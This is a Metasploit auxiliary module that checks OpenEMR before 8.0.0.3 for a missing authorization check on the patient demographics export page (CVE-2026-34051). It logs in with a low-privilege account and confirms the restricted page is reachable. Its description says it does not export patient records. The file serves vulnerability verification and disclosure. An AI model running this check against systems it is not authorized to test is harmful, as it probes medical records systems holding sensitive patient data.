##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  CONFIRM_PATTERN = /Export Patient Demographics XML/i.freeze

  FAIL_MARKERS = [
    'Access Denied',
    'aclCheckCore',
    'not authorized',
    'login_screen.php',
    'Site ID is missing',
    'session timeout'
  ].freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Import/Export Popup Missing ACL (export_xml.php)',
        'Description' => %q{
          OpenEMR versions prior to 8.0.0.3 perform no server-side authorization
          check in custom/export_xml.php (Export Patient Demographics XML). An
          authenticated user whose role is not offered this feature in the UI can
          still reach it by requesting the script directly, and can therefore
          export patient demographics. Version 8.0.0.3 adds a check of the
          'patients/demo' ACL.

          This module only confirms that the export page is reachable. It does not
          submit the export form or retrieve patient records. The supplied account
          must be a low-privilege account lacking the 'patients/demo' ACL, because
          an account holding that permission can legitimately load the page on
          patched versions as well.
        },
        'Author' => [
          'Rezwanul Haque',
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-34051']
        ],
        'DisclosureDate' => 'Apr 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGET_URI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Low-privilege OpenEMR username', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'Password for the OpenEMR user']),
        OptString.new('SITE', [true, 'The OpenEMR site ID', 'default'])
      ]
    )
  end

  def openemr_uri(*parts)
    normalize_uri(datastore['TARGET_URI'], *parts)
  end

  # Returns the first failure marker present in the text, or nil.
  def find_fail_marker(text)
    haystack = text.to_s.downcase
    FAIL_MARKERS.find { |marker| haystack.include?(marker.downcase) }
  end

  # Prefer newly issued cookies because OpenEMR rotates the session ID at login.
  def refresh_cookies(res, current)
    fresh = res.get_cookies
    fresh.to_s.empty? ? current : fresh
  end

  # Seeds a PHP session, authenticates, and follows the token_main redirect that
  # finalizes the session. Returns the session cookies, or nil on failure.
  def openemr_login
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => openemr_uri('interface', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      print_error('No response from the target while seeding the session')
      return nil
    end

    # The login screen may redirect to interface/login/login.php; the session
    # cookie is issued on this first response either way.
    cookies = res.get_cookies
    if cookies.to_s.empty?
      print_error('The target did not issue a session cookie; check TARGET_URI and SITE')
      return nil
    end

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => openemr_uri('interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'languageChoice' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD']
      }
    )

    unless res
      print_error('No response from the target to the login request')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP status during login: #{res.code}")
      return nil
    end

    location = res.headers['Location'].to_s
    login_output = "#{location}\n#{res.body}"
    if login_output.include?('login_screen.php') || login_output.include?('error=1')
      print_error('Login failed; check USERNAME, PASSWORD and SITE')
      return nil
    end

    unless location.include?('token_main')
      print_error('Login did not return the expected token_main redirect')
      return nil
    end

    cookies = refresh_cookies(res, cookies)
    finalize_session(location, cookies)
  end

  # Requests the token_main redirect target; the session is unusable until then.
  def finalize_session(location, cookies)
    begin
      redirect = URI.parse(location)
      params = URI.decode_www_form(redirect.query.to_s).to_h
    rescue URI::InvalidURIError, ArgumentError => e
      print_error("Could not parse the login redirect: #{e.message}")
      return nil
    end

    path = redirect.path.to_s
    path = openemr_uri('interface', 'main', path) unless path.start_with?('/')

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => path,
      'cookie' => cookies,
      'vars_get' => params
    )

    unless res
      print_error('No response from the target while finalizing the session')
      return nil
    end

    if res.code != 200 || res.body.to_s.include?('Site ID is missing')
      print_error("The session could not be finalized (HTTP #{res.code})")
      return nil
    end

    refresh_cookies(res, cookies)
  end

  # Returns the page title when it carries the marker, otherwise the marker text.
  def extract_evidence(body)
    title = body[%r{<title[^>]*>(.*?)</title>}im, 1].to_s.gsub(/\s+/, ' ').strip
    return title if title.match?(CONFIRM_PATTERN)

    body[CONFIRM_PATTERN]
  end

  def run
    print_status("Authenticating to OpenEMR as '#{datastore['USERNAME']}'")
    cookies = openemr_login
    return unless cookies

    print_status('Login succeeded and the session was finalized')

    export_uri = openemr_uri('custom', 'export_xml.php')
    print_status("Requesting #{export_uri}")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => export_uri,
      'cookie' => cookies,
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      print_error('No response from the target to the export page request')
      return
    end

    body = res.body.to_s
    marker = find_fail_marker("#{res.headers['Location']}\n#{body}")
    if marker
      print_error("Access was refused or the session is invalid (matched '#{marker}', HTTP #{res.code})")
      return
    end

    unless res.code == 200 && body.match?(CONFIRM_PATTERN)
      print_error("The export page marker was not found in the response (HTTP #{res.code})")
      return
    end

    evidence = extract_evidence(body)
    print_good("'#{datastore['USERNAME']}' reached the restricted export page: \"#{evidence}\"")
    print_warning("This result is only valid if the account lacks the 'patients/demo' ACL")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: name,
      refs: references,
      info: "User '#{datastore['USERNAME']}' reached #{export_uri}: #{evidence}"
    )
  end
end